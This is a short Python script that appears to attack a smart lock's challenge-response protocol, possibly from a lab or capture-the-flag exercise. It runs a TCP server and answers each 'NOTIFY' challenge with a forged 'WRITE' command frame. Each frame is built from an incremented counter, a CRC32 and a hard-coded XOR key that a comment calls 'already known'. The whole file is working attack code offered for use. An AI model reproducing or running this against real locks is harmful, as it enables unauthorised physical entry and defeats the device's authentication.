import socket
import zlib

HOST = "10.8.0.46"
PORT = 9101

#Protocol parameters already knowm 
KEY = bytes.fromhex("8600dd89c216797394a41a")
CMD_HANDLE = "0x0025"
OP = 0x03

counter = 823

 #Building the command frame using the received challenge
def c_frame(challenge_bytes: bytes, cnt: int) -> bytes:
    body = bytes([OP]) + cnt.to_bytes(2, "little") + challenge_bytes
    crc = (zlib.crc32(body) & 0xFFFFFFFF).to_bytes(4, "little")

    plain = body + crc
    return bytes(p ^ k for p, k in zip(plain, KEY))


def main() -> None:
    global counter
    #TCP server start
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as srv:
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((HOST, PORT))
        srv.listen(5)
        print(f"Listening on {HOST}:{PORT}")
        
        # waiting for the incoming connection 
        while True:
            conn, addr = srv.accept()
            with conn:
                stream = conn.makefile("rwb", buffering=0)
                for raw in stream:
                    line = raw.decode( "utf-8",  errors="ignore").strip()
                    if not line:
                        continue
                    parts = line.split()
                    
                    #extract the challenge
                    if len(parts) >= 3 and parts[0] == "NOTIFY":
                        chal = bytes.fromhex(parts[2])
                        counter += 1
                        frame = c_frame(chal, counter)
                       
                       #Send the WRITE response to the lock
                        stream.write(f"WRITE {CMD_HANDLE} {frame.hex()}\n".encode("utf-8"))




if __name__ == "__main__":
    main()